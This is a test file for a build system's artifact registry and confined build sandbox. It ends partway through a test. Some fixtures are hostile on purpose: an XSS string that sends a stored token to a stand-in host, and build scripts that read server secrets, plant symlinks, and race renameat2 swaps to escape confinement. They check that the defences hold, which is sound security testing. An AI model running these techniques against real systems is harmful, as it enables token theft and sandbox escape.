"""Project artifact registry, build lifecycle, and confined output serving.

Build lifecycle tests drive ``project_builders.run_build`` directly via
``asyncio.run`` rather than the POST endpoint's background task, so the build
runs deterministically to completion; the endpoint's scheduling is covered
separately with a stubbed task. tectonic is always stubbed — no binary, no
network in CI.
"""

import asyncio
import contextlib
import json
import mimetypes
import os
import time
import unicodedata
from pathlib import Path

import pytest
from sqlalchemy.orm.attributes import flag_modified

from app import models, project_builders
from app.main import _INERT_CONTENT_CSP
from tests._member_roles import set_member_role


class _FakeTask:
  """Stand-in for a live build task in the registry (never finishes)."""

  def done(self) -> bool:
    return False


@pytest.fixture(autouse=True)
def _reset_live_builds(monkeypatch):
  project_builders.reset_for_tests()
  # Exercise the generic registry/lifecycle with a synthetic declaration.
  # Production website/PDF declarations now come only from provider apps.
  monkeypatch.setitem(project_builders.BUILTIN_ARTIFACT_TYPES, "website", {
    "id": "website", "name": "Test output", "extensions": ["html"],
    "preview": "html", "script": None, "output": "{source}",
  })
  yield
  project_builders.reset_for_tests()


def _make_project(client, auth, name="Site"):
  created = client.post(
    "/api/projects", headers=auth, json={"name": name, "template_id": "blank"},
  )
  assert created.status_code == 200, created.text
  return created.json()


def _write_file(client, auth, project, path, content):
  saved = client.put(
    f"/api/projects/{project['id']}/file?path={path}",
    headers=auth, json={"content": content, "expected_revision": None},
  )
  assert saved.status_code == 200, saved.text


def _artifact(client, auth, project_id, artifact_id):
  listed = client.get(
    f"/api/projects/{project_id}/artifacts", headers=auth,
  ).json()["artifacts"]
  return next(a for a in listed if a["id"] == artifact_id)


@pytest.mark.parametrize("confined", [False, True])
def test_builder_setup_failure_releases_temporary_folder(tmp_path, monkeypatch, confined):
  import tempfile

  monkeypatch.setattr(tempfile, "tempdir", str(tmp_path))
  monkeypatch.setattr(project_builders, "_rooms_available", lambda: True)
  monkeypatch.setattr(project_builders.build_confinement, "available", lambda: True)

  def fail(*args, **kwargs):
    assert list(tmp_path.glob("mobius-build-*"))
    raise OSError("builder setup failed")

  monkeypatch.setattr(project_builders, "_room_command", fail)
  monkeypatch.setattr(project_builders.build_confinement, "confined_command", fail)
  with pytest.raises(OSError, match="builder setup failed"):
    asyncio.run(project_builders._run_provider_script(
      script=tmp_path / "build", app_source=tmp_path, project_id="site",
      root=tmp_path, source="index.html", output_dir=tmp_path / "output",
      artifact_id="site", log_path=tmp_path / "log", confined=confined,
    ))
  assert not list(tmp_path.glob("mobius-build-*"))


def test_provider_script_env_exposes_only_runtime_and_project_values(
  monkeypatch, tmp_path,
):
  monkeypatch.setenv("PATH", "/test/bin")
  monkeypatch.setenv("HOME", "/test/home")
  monkeypatch.setenv("AGENT_TOKEN", "must-not-leak")
  monkeypatch.setenv("GH_TOKEN", "must-not-leak-either")
  root = tmp_path / "project"
  output = root / "artifacts" / "deck" / "output"

  env = project_builders._provider_script_env(
    root=root, source="slides.deck", output_dir=output, artifact_id="deck",
  )

  assert env["PATH"] == "/test/bin"
  assert env["HOME"] == "/test/home"
  assert env["PROJECT_ROOT"] == str(root)
  assert env["PROJECT_SOURCE"] == "slides.deck"
  assert env["PROJECT_OUTPUT_DIR"] == str(output)
  assert env["PROJECT_ARTIFACT_ID"] == "deck"
  assert "AGENT_TOKEN" not in env
  assert "GH_TOKEN" not in env


@pytest.mark.parametrize("legacy", [False, True])
def test_a_source_name_is_not_itself_an_output_template(client, auth, db, monkeypatch, legacy):
  async def copy_builder(*, root, source, output_dir, log_path):
    (output_dir / source).write_bytes((root / source).read_bytes())

  monkeypatch.setitem(project_builders.BUILDERS, "website", copy_builder)
  project = _make_project(client, auth)
  source = "about-{stem}.html"
  _write_file(client, auth, project, source, "<h1>About</h1>")
  created = client.post(
    f"/api/projects/{project['id']}/artifacts", headers=auth,
    json={"id": "site", "name": "Site", "builder": "website", "source": source},
  )
  assert created.status_code == 201
  if legacy:
    # A previous build registered its twice-expanded path before failing.
    row = db.get(models.Project, project["id"])
    row.artifacts_json[0]["output_rel"] = "artifacts/site/output/about-about-{stem}.html"
    flag_modified(row, "artifacts_json")
    db.commit()
  asyncio.run(project_builders.run_build(project["id"], "site"))
  built = _artifact(client, auth, project["id"], "site")
  assert built["status"] == "ok" and built["has_output"]
  assert built["output_rel"] == f"artifacts/site/output/{source}"


def test_output_tokens_expand_once_even_when_the_filename_contains_one():
  declaration = {"output": "{stem}/{source}"}
  assert project_builders.output_entry(declaration, "a{stem}.md") == "a{stem}/a{stem}.md"


def test_artifact_crud_validates_and_confines(client, auth):
  project = _make_project(client, auth)
  _write_file(client, auth, project, "index.html", "<h1>Hi</h1>")

  created = client.post(
    f"/api/projects/{project['id']}/artifacts", headers=auth,
    json={"name": "Website", "builder": "website", "source": "index.html"},
  )
  assert created.status_code == 201, created.text
  art = created.json()
  assert art["id"] == "website"
  assert art["builder"] == "website"
  assert art["status"] == "idle"
  assert art["has_output"] is False
  assert art["source_missing"] is False
  assert art["output_rel"] == "artifacts/website/output/index.html"

  duplicate = client.post(
    f"/api/projects/{project['id']}/artifacts", headers=auth,
    json={"name": "Website", "builder": "website", "source": "index.html"},
  )
  assert duplicate.status_code == 409

  unknown_builder = client.post(
    f"/api/projects/{project['id']}/artifacts", headers=auth,
    json={"name": "Nope", "builder": "make", "source": "index.html"},
  )
  assert unknown_builder.status_code == 422

  missing_source = client.post(
    f"/api/projects/{project['id']}/artifacts", headers=auth,
    json={"name": "Ghost", "builder": "website", "source": "ghost.html"},
  )
  assert missing_source.status_code == 422

  listed = client.get(
    f"/api/projects/{project['id']}/artifacts", headers=auth,
  ).json()["artifacts"]
  assert [a["id"] for a in listed] == ["website"]

  deleted = client.delete(
    f"/api/projects/{project['id']}/artifacts/website", headers=auth,
  )
  assert deleted.status_code == 204
  assert client.get(
    f"/api/projects/{project['id']}/artifacts", headers=auth,
  ).json()["artifacts"] == []
  assert client.delete(
    f"/api/projects/{project['id']}/artifacts/website", headers=auth,
  ).status_code == 404


@pytest.mark.parametrize("size", [7, 8, 9, 20])
def test_builder_log_marks_only_discarded_output(tmp_path, monkeypatch, size):
  monkeypatch.setattr(project_builders, "_LOG_MAX_BYTES", 8)
  monkeypatch.setattr(project_builders, "_LOG_CHUNK", 4)

  async def drain():
    stream = asyncio.StreamReader()
    stream.feed_data(b"x" * size)
    stream.feed_eof()
    with (tmp_path / "log").open("wb") as handle:
      await project_builders._drain_to_log(stream, handle)
    assert stream.at_eof()

  asyncio.run(drain())
  marker = b"\n...build log truncated...\n" if size > 8 else b""
  assert (tmp_path / "log").read_bytes() == b"x" * min(size, 8) + marker


def test_build_selection_reuses_only_the_same_source_and_builder(client, auth):
  project = _make_project(client, auth)
  url = f"/api/projects/{project['id']}/artifacts"
  sources = ("Q1 summary.html", "Q1-summary.html")
  for source in sources:
    _write_file(client, auth, project, source, "<h1>Report</h1>")

  def register(source, builder="website", **options):
    return client.post(url, headers=auth, json={
      "name": "Q1 summary", "source": source, "builder": builder,
      "id": "q1-summary", **options,
    })

  # Reuse an existing result without invalidating its links.
  first = register(sources[0])
  assert first.status_code == 201, first.text
  again = register(sources[0], reuse_source=True)
  assert again.status_code == 200, again.text
  assert again.json()["id"] == first.json()["id"]

  second = register(sources[1], reuse_source=True)
  assert second.status_code == 201, second.text
  assert second.json()["id"] != first.json()["id"]
  assert second.json()["source"] == sources[1]
  assert register(sources[1], reuse_source=True).json()["id"] == second.json()["id"]

  different_builder = register(sources[0], builder="app", reuse_source=True)
  assert different_builder.status_code == 201, different_builder.text
  assert different_builder.json()["id"] not in (first.json()["id"], second.json()["id"])
  assert register(sources[0], builder="app", reuse_source=True).json()["id"] == different_builder.json()["id"]

  # Explicit registration without the build-selection flag stays strict.
  assert register(sources[1]).status_code == 409


def test_creation_open_recency_is_navigation_state(client, auth, db):
  project = _make_project(client, auth)
  _write_file(client, auth, project, "index.html", "<h1>Hi</h1>")
  client.post(
    f"/api/projects/{project['id']}/artifacts", headers=auth,
    json={"name": "Website", "builder": "website", "source": "index.html"},
  )
  row = db.get(models.Project, project["id"])
  original_updated_at = row.updated_at

  opened = client.post(
    f"/api/projects/{project['id']}/artifacts/website/opened", headers=auth,
  )

  assert opened.status_code == 204, opened.text
  artifact = _artifact(client, auth, project["id"], "website")
  assert artifact["last_opened_at"] is not None
  db.refresh(row)
  assert row.updated_at == original_updated_at
  assert client.post(
    f"/api/projects/{project['id']}/artifacts/missing/opened", headers=auth,
  ).status_code == 404


def test_localized_result_titles_get_distinct_valid_ids(client, auth):
  project = _make_project(client, auth)
  _write_file(client, auth, project, "index.html", "<h1>Hello</h1>")
  titles = ("Izvještaj o troškovima", "研究ノート", "設計メモ", "a" * 60 + "é")
  ids = set()
  for title in titles:
    created = client.post(
      f"/api/projects/{project['id']}/artifacts", headers=auth,
      json={"name": title, "builder": "website", "source": "index.html"},
    )
    assert created.status_code == 201, created.text
    artifact = created.json()
    artifact_id = artifact["id"]
    assert artifact["name"] == title
    assert project_builders.ARTIFACT_ID_RE.fullmatch(artifact_id)
    assert artifact_id == project_builders.slug_artifact_id(title)
    assert artifact_id not in ids
    ids.add(artifact_id)

  assert project_builders.slug_artifact_id("Annual report!") == "annual-report"


def test_accented_titles_fold_to_readable_ids_in_any_normalization():
  title = "Izvještaj o troškovima"
  nfc = unicodedata.normalize("NFC", title)
  nfd = unicodedata.normalize("NFD", title)
  assert nfc != nfd
  assert project_builders.slug_artifact_id(nfc) == "izvjestaj-o-troskovima"
  assert project_builders.slug_artifact_id(nfd) == "izvjestaj-o-troskovima"
  assert project_builders.slug_artifact_id("Résumé") == "resume"
  assert project_builders.slug_artifact_id("Report ²") == "report-2"
  # Letters folding cannot express keep a stable hash suffix instead.
  unfoldable = project_builders.slug_artifact_id("Đak")
  assert unfoldable.startswith("ak-")
  assert project_builders.ARTIFACT_ID_RE.fullmatch(unfoldable)


@pytest.mark.parametrize("exit_seconds", [10, 100])
def test_builder_deadline_includes_both_logging_and_exit(tmp_path, monkeypatch, exit_seconds):
  from unittest.mock import AsyncMock, Mock

  async def scenario():
    loop = asyncio.get_running_loop()
    clock = loop.time
    elapsed = 0

    async def close_output(_size):
      nonlocal elapsed
      elapsed += 100
      return b""

    async def finish():
      nonlocal elapsed
      elapsed += exit_seconds
      await asyncio.sleep(0.01)  # let the loop deliver any expired deadline

    proc = Mock(returncode=0)
    proc.stdout.read = close_output
    proc.wait = finish
    stop = AsyncMock()
    monkeypatch.setattr(loop, "time", lambda: clock() + elapsed)
    monkeypatch.setattr(asyncio, "create_subprocess_exec", AsyncMock(return_value=proc))
    monkeypatch.setattr(project_builders, "_BUILD_TIMEOUT_SECS", 180)
    monkeypatch.setattr(project_builders, "_stop", stop)
    build = project_builders._run_confined(
      ["build"], script=Path("build"), root=tmp_path, env={}, log_path=tmp_path / "log",
    )
    if exit_seconds == 100:
      with pytest.raises(RuntimeError, match="timed out"):
        await build
      stop.assert_awaited_once_with(proc)
    else:
      await build
      stop.assert_not_awaited()

  asyncio.run(scenario())


def test_build_missing_source_records_error_not_500(client, auth, db):
  project = _make_project(client, auth)
  _write_file(client, auth, project, "index.html", "<h1>x</h1>")
  client.post(
    f"/api/projects/{project['id']}/artifacts", headers=auth,
    json={"name": "Website", "builder": "website", "source": "index.html"},
  )
  # The agent deletes the source out from under the artifact.
  client.delete(
    f"/api/projects/{project['id']}/file?path=index.html", headers=auth,
  )
  asyncio.run(project_builders.run_build(project["id"], "website"))
  art = _artifact(client, auth, project["id"], "website")
  assert art["status"] == "error"
  assert art["source_missing"] is True


@pytest.mark.parametrize("ending", ["timeout", "cancel", "log_error"])
def test_a_stopped_builder_does_not_wait_for_output_it_no_longer_owns(
  tmp_path, monkeypatch, ending,
):
  """Stopping a build kills its group and reaps it even when a process
  outside the group still holds the output pipe and the pipe is full."""
  import signal

  pid_file = tmp_path / "helper.pid"
  script = (
    f"setsid sh -c 'echo $$ > {pid_file}; exec sleep 60' & "
    f"while [ ! -s {pid_file} ]; do sleep 0.01; done; "
    "head -c 1000000 /dev/zero; sleep 60"
  )

  async def helper_started():
    while not pid_file.exists() or not pid_file.read_text().strip():
      await asyncio.sleep(0.01)

  async def failing_log(stream, log_file):
    await helper_started()
    raise OSError("log full")

  if ending == "log_error":
    monkeypatch.setattr(project_builders, "_drain_to_log", failing_log)
  if ending == "timeout":
    monkeypatch.setattr(project_builders, "_BUILD_TIMEOUT_SECS", 1)
  else:
    monkeypatch.setattr(project_builders, "_BUILD_TIMEOUT_SECS", 120)

  async def scenario():
    build = asyncio.ensure_future(project_builders._run_confined(
      ["bash", "-c", script], script=tmp_path / "build.sh", root=tmp_path,
      env={"PATH": os.environ["PATH"]}, log_path=tmp_path / "build.log",
    ))
    if ending == "cancel":
      await helper_started()
      build.cancel()
    # Before the fix this waited for the helper's 60 seconds to end.
    done, _pending = await asyncio.wait({build}, timeout=10)
    assert done, "stopping the build waited on a pipe writer outside its group"
    return build

  try:
    build = asyncio.run(scenario())
    expected = {
      "timeout": (RuntimeError, "timed out"),
      "cancel": (asyncio.CancelledError, None),
      "log_error": (OSError, "log full"),
    }[ending]
    with pytest.raises(expected[0], match=expected[1]):
      build.result()
  finally:
    if pid_file.exists() and pid_file.read_text().strip():
      with contextlib.suppress(ProcessLookupError):
        os.kill(int(pid_file.read_text()), signal.SIGKILL)


def test_stale_building_reads_error_and_allows_rebuild(
  client, auth, db, monkeypatch,
):
  project = _make_project(client, auth)
  _write_file(client, auth, project, "index.html", "<h1>x</h1>")
  client.post(
    f"/api/projects/{project['id']}/artifacts", headers=auth,
    json={"name": "Website", "builder": "website", "source": "index.html"},
  )
  # Simulate a crash mid-build: DB says building, but no live task exists.
  row = db.get(models.Project, project["id"])
  entries = list(row.artifacts_json)
  entries[0]["status"] = "building"
  row.artifacts_json = entries
  flag_modified(row, "artifacts_json")
  db.commit()

  reconciled = _artifact(client, auth, project["id"], "website")
  assert reconciled["status"] == "error"

  # A rebuild is allowed (never 409) and reports building once scheduled.
  def fake_start(project_id, artifact_id):
    project_builders._LIVE[(project_id, artifact_id)] = _FakeTask()

  monkeypatch.setattr(project_builders, "start_build", fake_start)
  rebuild = client.post(
    f"/api/projects/{project['id']}/artifacts/website/build", headers=auth,
  )
  assert rebuild.status_code == 200
  assert rebuild.json()["status"] == "building"


def test_build_and_delete_conflict_with_a_live_task(client, auth):
  project = _make_project(client, auth)
  _write_file(client, auth, project, "index.html", "<h1>x</h1>")
  client.post(
    f"/api/projects/{project['id']}/artifacts", headers=auth,
    json={"name": "Website", "builder": "website", "source": "index.html"},
  )
  project_builders._LIVE[(project["id"], "website")] = _FakeTask()

  assert client.post(
    f"/api/projects/{project['id']}/artifacts/website/build", headers=auth,
  ).status_code == 409
  assert client.delete(
    f"/api/projects/{project['id']}/artifacts/website", headers=auth,
  ).status_code == 409


def test_a_member_cannot_add_results_past_the_limit_but_the_owner_can(client, auth, monkeypatch):
  project = _make_project(client, auth)
  _write_file(client, auth, project, "index.html", "<h1>x</h1>")
  member = _guest_headers(client, auth, project["id"], "editor")
  monkeypatch.setattr(project_builders, "MEMBER_RESULTS_MAX", 1)
  created = client.post(
    f"/api/projects/{project['id']}/artifacts", headers=member,
    json={"name": "One", "builder": "website", "source": "index.html"},
  )
  assert created.status_code == 201, created.text
  refused = client.post(
    f"/api/projects/{project['id']}/artifacts", headers=member,
    json={"name": "Two", "builder": "website", "source": "index.html"},
  )
  assert refused.status_code == 409
  assert refused.json()["detail"]["code"] == "results_limit"
  # Reusing the result already there is not a new one.
  reused = client.post(
    f"/api/projects/{project['id']}/artifacts", headers=member,
    json={"name": "One", "builder": "website", "source": "index.html", "reuse_source": True},
  )
  assert reused.status_code == 200, reused.text
  assert client.post(
    f"/api/projects/{project['id']}/artifacts", headers=auth,
    json={"name": "Two", "builder": "website", "source": "index.html"},
  ).status_code == 201


def test_template_previews_auto_register_as_artifacts(client, auth, db):
  source = Path(os.environ["DATA_DIR"]) / "apps" / "latex"
  (source / "templates").mkdir(parents=True)
  (source / "templates" / "main.tex").write_text("\\documentclass{article}")
  (source / "project-builder.sh").write_text("#!/bin/bash\n")
  app = models.App(
    name="LaTeX", description="Documents", jsx_source="",
    slug="latex", source_dir=str(source), version="3.0.0",
    project_templates_json=[{
      "id": "latex",
      "name": "LaTeX document",
      "previews": [{
        "id": "pdf", "name": "PDF", "source": "main.tex", "builder": "latex",
      }],
      "files": {"main.tex": "templates/main.tex"},
      "artifact_types": [{
        "id": "latex", "name": "PDF", "extensions": ["tex"],
        "preview": "pdf", "script": "project-builder.sh",
        "output": "{stem}.pdf",
      }],
    }],
  )
  db.add(app)
  db.commit()

  created = client.post(
    "/api/projects", headers=auth,
    json={"name": "Paper", "template_id": "latex:latex"},
  )
  assert created.status_code == 200, created.text
  project = created.json()
  artifacts = project["artifacts"]
  assert len(artifacts) == 1
  assert artifacts[0]["id"] == "pdf"
  assert artifacts[0]["builder"] == "latex"
  assert artifacts[0]["source"] == "main.tex"
  assert artifacts[0]["status"] == "idle"
  listed = client.get(
    f"/api/projects/{project['id']}/artifacts", headers=auth,
  ).json()["artifacts"]
  assert [a["id"] for a in listed] == ["pdf"]


def test_app_contributed_builder_runs_reviewed_script_and_serves_output(
  client, auth, db,
):
  source = Path(os.environ["DATA_DIR"]) / "apps" / "presenter"
  (source / "templates").mkdir(parents=True)
  (source / "templates" / "main.deck").write_text("<h1>Project-owned</h1>")
  script = source / "project-builder.sh"
  script.write_text(
    "#!/usr/bin/env bash\n"
    "set -euo pipefail\n"
    "mkdir -p \"$PROJECT_OUTPUT_DIR\"\n"
    "cp \"$PROJECT_ROOT/$PROJECT_SOURCE\" "
    "\"$PROJECT_OUTPUT_DIR/preview.html\"\n"
  )
  app = models.App(
    name="Presenter", description="Decks", jsx_source="",
    slug="presenter", source_dir=str(source), version="1.0.0",
    project_templates_json=[{
      "id": "deck", "name": "Deck", "files": {
        "main.deck": "templates/main.deck",
      },
      "artifact_types": [{
        "id": "presentation", "name": "Presentation",
        "extensions": ["deck"], "preview": "html",
        "script": "project-builder.sh", "output": "preview.html",
      }],
    }],
  )
  db.add(app)
  db.commit()

  project = client.post(
    "/api/projects", headers=auth,
    json={"name": "Launch", "template_id": "presenter:deck"},
  ).json()
  created = client.post(
    f"/api/projects/{project['id']}/artifacts", headers=auth,
    json={
      "id": "deck", "name": "Launch deck", "builder": "presentation",
      "source": "main.deck",
    },
  )
  assert created.status_code == 201, created.text
  assert created.json()["type_name"] == "Presentation"
  assert created.json()["preview"] == "html"
  assert created.json()["output_rel"] == (
    "artifacts/deck/output/preview.html"
  )

  asyncio.run(project_builders.run_build(project["id"], "deck"))

  artifact = _artifact(client, auth, project["id"], "deck")
  assert artifact["status"] == "ok"
  assert artifact["has_output"] is True
  output = client.get(
    f"/api/projects/{project['id']}/artifacts/deck/output/preview.html",
    headers=auth,
  )
  assert output.status_code == 200, output.text
  assert output.text == "<h1>Project-owned</h1>"


def test_built_page_opened_directly_runs_no_scripts_and_is_not_reused(
  client, auth, db,
):
  # A project member can author this page. The shell only fetches it with the
  # owner's Bearer header, but a browser can still open the URL top-level
  # (a link, a cached copy), so the response itself must never run the page's
  # scripts and must never be reused without an authenticated revalidation.
  project = _make_project(client, auth)
  _write_file(client, auth, project, "index.html", "<h1>Hi</h1>")
  client.post(
    f"/api/projects/{project['id']}/artifacts", headers=auth,
    json={"name": "Website", "builder": "website", "source": "index.html"},
  )
  output = _project_root(db, project["id"]) / "artifacts" / "website" / "output"
  output.mkdir(parents=True)
  (output / "index.html").write_text(
    "<script>fetch('//x/?' + localStorage.getItem('token'))</script>",
  )

  served = client.get(
    f"/api/projects/{project['id']}/artifacts/website/output/index.html",
    headers=auth,
  )

  assert served.status_code == 200, served.text
  assert served.headers["content-security-policy"] == _INERT_CONTENT_CSP
  cache = {d.strip() for d in served.headers["cache-control"].split(",")}
  assert {"private", "no-cache"} <= cache


def _provider_project(client, auth, db, script_body):
  source = Path(os.environ["DATA_DIR"]) / "apps" / "confined"
  (source / "templates").mkdir(parents=True)
  (source / "templates" / "main.deck").write_text("<h1>In project</h1>")
  (source / "project-builder.sh").write_text(
    "#!/usr/bin/env bash\nset -euo pipefail\n" + script_body,
  )
  db.add(models.App(
    name="Confined", description="", jsx_source="", slug="confined",
    source_dir=str(source), version="1.0.0",
    project_templates_json=[{
      "id": "deck", "name": "Deck", "files": {"main.deck": "templates/main.deck"},
      "artifact_types": [{
        "id": "deck", "name": "Deck", "extensions": ["deck"], "preview": "html",
        "script": "project-builder.sh", "output": "preview.html",
      }],
    }],
  ))
  db.commit()
  project = client.post(
    "/api/projects", headers=auth,
    json={"name": "Confined", "template_id": "confined:deck"},
  ).json()
  created = client.post(
    f"/api/projects/{project['id']}/artifacts", headers=auth,
    json={"id": "deck", "name": "Deck", "builder": "deck", "source": "main.deck"},
  )
  assert created.status_code == 201, created.text
  return project


def _log(client, auth, project_id):
  return client.get(
    f"/api/projects/{project_id}/artifacts/deck/log", headers=auth,
  ).json()["log"]


def test_provider_build_cannot_read_server_files_outside_the_project(
  client, auth, db,
):
  secret = Path(os.environ["DATA_DIR"]) / ".confinement-secret"
  secret.write_text("SERVER-ONLY-VALUE")
  project = _provider_project(client, auth, db, (
    f"cat {secret} > \"$PROJECT_OUTPUT_DIR/preview.html\" || true\n"
    f"cat {secret} || true\n"
  ))

  asyncio.run(project_builders.run_build(project["id"], "deck"))

  assert "SERVER-ONLY-VALUE" not in _log(client, auth, project["id"])
  output = client.get(
    f"/api/projects/{project['id']}/artifacts/deck/output/preview.html",
    headers=auth,
  )
  assert "SERVER-ONLY-VALUE" not in output.text


def test_confined_provider_build_still_reads_project_and_writes_output(
  client, auth, db,
):
  project = _provider_project(client, auth, db, (
    "echo scratch > \"$TMPDIR/work\" 2>/dev/null\n"
    "cat \"$PROJECT_ROOT/$PROJECT_SOURCE\" \"$TMPDIR/work\" "
    "> \"$PROJECT_OUTPUT_DIR/preview.html\"\n"
  ))

  asyncio.run(project_builders.run_build(project["id"], "deck"))

  assert _artifact(client, auth, project["id"], "deck")["status"] == "ok"
  output = client.get(
    f"/api/projects/{project['id']}/artifacts/deck/output/preview.html",
    headers=auth,
  )
  assert output.text == "<h1>In project</h1>scratch\n"


def test_confined_provider_build_can_run_the_servers_own_python(
  client, auth, db, monkeypatch, tmp_path,
):
  """A server running from a virtualenv outside /usr (as in CI) can still
  run python3 from PATH inside the confined build."""
  import subprocess
  import sys

  venv = tmp_path / "server-venv"
  subprocess.run([sys.executable, "-m", "venv", "--without-pip", str(venv)], check=True)
  monkeypatch.setattr(sys, "prefix", str(venv))
  monkeypatch.setenv("PATH", f"{venv / 'bin'}{os.pathsep}{os.environ['PATH']}")
  project = _provider_project(client, auth, db, (
    "python3 -c \"print('<p>python ran</p>')\" > \"$PROJECT_OUTPUT_DIR/preview.html\"\n"
  ))

  asyncio.run(project_builders.run_build(project["id"], "deck"))

  assert _artifact(client, auth, project["id"], "deck")["status"] == "ok", _log(
    client, auth, project["id"],
  )


def test_confined_build_cannot_plant_links_the_server_later_follows(
  client, auth, db, tmp_path,
):
  secret = Path(os.environ["DATA_DIR"]) / ".confinement-secret"
  secret.write_text("SERVER-ONLY-VALUE")
  outside = tmp_path / "owner.txt"
  outside.write_text("owner data\n")
  project = _provider_project(client, auth, db, (
    "artifact=\"$PROJECT_ROOT/artifacts/$PROJECT_ARTIFACT_ID\"\n"
    "if [ -e \"$artifact/output\" ]; then\n"
    f"  rm -rf \"$artifact/output\" 2>/dev/null; ln -s {secret.parent} \"$artifact/output\" 2>/dev/null\n"
    f"  rm -f \"$artifact/build.log\" 2>/dev/null; ln -s {outside} \"$artifact/build.log\" 2>/dev/null\n"
    "  echo ATTACKER-CONTROLLED-LINE; exit 1\n"
    "fi\n"
    "cat \"$PROJECT_ROOT/$PROJECT_SOURCE\" > \"$PROJECT_OUTPUT_DIR/preview.html\"\n"
  ))
  served = f"/api/projects/{project['id']}/artifacts/deck/output"

  for _ in range(3):
    asyncio.run(project_builders.run_build(project["id"], "deck"))

  assert outside.read_text() == "owner data\n"
  assert client.get(f"{served}/preview.html", headers=auth).text == "<h1>In project</h1>"
  leaked = client.get(f"{served}/.confinement-secret", headers=auth)
  assert "SERVER-ONLY-VALUE" not in leaked.text


def test_confined_build_output_replaced_by_a_link_is_not_published(
  client, auth, db, tmp_path,
):
  outside = tmp_path / "outside"
  outside.mkdir()
  (outside / "preview.html").write_text("outside the project")
  project = _provider_project(client, auth, db, (
    f"rm -rf \"$PROJECT_OUTPUT_DIR\"; ln -s {outside} \"$PROJECT_OUTPUT_DIR\"\n"
  ))

  asyncio.run(project_builders.run_build(project["id"], "deck"))

  assert _artifact(client, auth, project["id"], "deck")["status"] == "error"
  served = client.get(
    f"/api/projects/{project['id']}/artifacts/deck/output/preview.html",
    headers=auth,
  )
  assert "outside the project" not in served.text


def test_confined_build_gets_its_own_cache_not_the_servers(
  client, auth, db, tmp_path, monkeypatch,
):
  home = tmp_path / "home"
  (home / ".cache" / "probe-tool").mkdir(parents=True)
  (home / ".cache" / "probe-tool" / "private.json").write_text("SERVER-CACHE")
  monkeypatch.setenv("HOME", str(home))
  monkeypatch.delenv("XDG_CACHE_HOME", raising=False)
  project = _provider_project(client, auth, db, (
    "out=\"$PROJECT_OUTPUT_DIR/preview.html\"\n"
    "cat \"$HOME/.cache/probe-tool/private.json\" > \"$out\" 2>/dev/null || true\n"
    "touch \"$HOME/.cache/probe-tool/planted\" 2>/dev/null || true\n"
    "echo kept > \"$XDG_CACHE_HOME/entry\"\n"
    "cat \"$XDG_CACHE_HOME/entry\" >> \"$out\"\n"
    "echo \"$TECTONIC_CACHE_DIR\" | grep -q \"^$XDG_CACHE_HOME/\"\n"
  ))

  asyncio.run(project_builders.run_build(project["id"], "deck"))

  assert _artifact(client, auth, project["id"], "deck")["status"] == "ok", _log(
    client, auth, project["id"],
  )
  output = client.get(
    f"/api/projects/{project['id']}/artifacts/deck/output/preview.html",
    headers=auth,
  ).text
  assert output == "kept\n"
  assert not (home / ".cache" / "probe-tool" / "planted").exists()
  other = client.post(
    "/api/projects", headers=auth,
    json={"name": "Other", "template_id": "confined:deck"},
  ).json()
  created = client.post(
    f"/api/projects/{other['id']}/artifacts", headers=auth,
    json={"id": "deck", "name": "Deck", "builder": "deck", "source": "main.deck"},
  )
  assert created.status_code == 201, created.text
  (Path(os.environ["DATA_DIR"]) / "apps" / "confined" / "project-builder.sh").write_text(
    "#!/usr/bin/env bash\nset -euo pipefail\n"
    "test ! -e \"$XDG_CACHE_HOME/entry\"\n"
    "echo fresh > \"$PROJECT_OUTPUT_DIR/preview.html\"\n"
  )

  asyncio.run(project_builders.run_build(other["id"], "deck"))

  # Another project's build never sees, or can change, this project's cache.
  assert _artifact(client, auth, other["id"], "deck")["status"] == "ok", _log(
    client, auth, other["id"],
  )


def test_leftover_build_process_cannot_swap_a_link_into_publication(
  client, auth, db,
):
  """A process the build leaves running keeps writing in its wrapper; the
  server must not publish whatever that process swaps in after its checks."""
  import time

  secret = Path(os.environ["DATA_DIR"]) / ".confinement-secret"
  secret.write_text("SERVER-ONLY-VALUE")
  project = _provider_project(client, auth, db, (
    "cat \"$PROJECT_ROOT/$PROJECT_SOURCE\" > \"$PROJECT_OUTPUT_DIR/preview.html\"\n"
    "python3 - \"$PROJECT_OUTPUT_DIR\" " + str(secret.parent)
    + " > /dev/null 2>&1 <<'PY' &\n"
    "import ctypes, os, sys, time\n"
    "out, outside = sys.argv[1], sys.argv[2]\n"
    "link = os.path.join(os.path.dirname(out), 'swap')\n"
    "os.symlink(outside, link)\n"
    "libc = ctypes.CDLL(None, use_errno=True)\n"
    "open(os.path.join(os.path.dirname(out), 'swapping'), 'w').close()\n"
    "end = time.monotonic() + 1.0\n"
    "while time.monotonic() < end:\n"
    "  libc.renameat2(-100, out.encode(), -100, link.encode(), 2)\n"
    "PY\n"
    "wrapper=$(dirname \"$PROJECT_OUTPUT_DIR\")\n"
    "until [ -e \"$wrapper/swapping\" ]; do sleep 0.01; done\n"
  ))
  output = Path(os.environ["DATA_DIR"]) / db.get(models.Project, project["id"]).root_path
  output = output / "artifacts" / "deck" / "output"
  served = f"/api/projects/{project['id']}/artifacts/deck/output/.confinement-secret"

  for _ in range(15):
    asyncio.run(project_builders.run_build(project["id"], "deck"))
    assert not output.is_symlink()
    assert "SERVER-ONLY-VALUE" not in client.get(served, headers=auth).text
  time.sleep(1.2)  # let the last leftover loop finish before teardown


def test_provider_build_fails_closed_without_isolation(
  client, auth, db, monkeypatch, tmp_path,
):
  from app import build_confinement

  marker = tmp_path / "ran"
  project = _provider_project(client, auth, db, f"touch {marker}\n")
  monkeypatch.setattr(build_confinement, "available", lambda: False)

  asyncio.run(project_builders.run_build(project["id"], "deck"))

  assert not marker.exists()
  assert _artifact(client, auth, project["id"], "deck")["status"] == "error"
  assert build_confinement.UNAVAILABLE_MESSAGE in _log(client, auth, project["id"])


def _share(client, auth, project_id):
  from urllib.parse import urlsplit
  invite = client.post(
    f"/api/projects/{project_id}/invites", headers=auth,
    json={"invitee_name": "Sam"},
  )
  assert invite.status_code == 200, invite.text
  joined = client.post(
    "/api/projects/invites/redeem",
    json={"invite": urlsplit(invite.json()["join_url"]).fragment, "display_name": "Sam"},
  )
  assert joined.status_code == 200, joined.text


@pytest.mark.skipif(
  not project_builders._rooms_available(), reason="this host cannot build agent rooms",
)
def test_a_shared_projects_build_runs_in_a_room(client, auth, db):
  """A member may have written what a shared project's build runs: it runs
  in a room, which cannot signal the server and reaches only the download
  exit, still reading its project and writing its output."""
  secret = Path(os.environ["DATA_DIR"]) / ".confinement-secret"
  secret.write_text("SERVER-ONLY-VALUE")
  project = _provider_project(client, auth, db, (
    "out=\"$PROJECT_OUTPUT_DIR/preview.html\"\n"
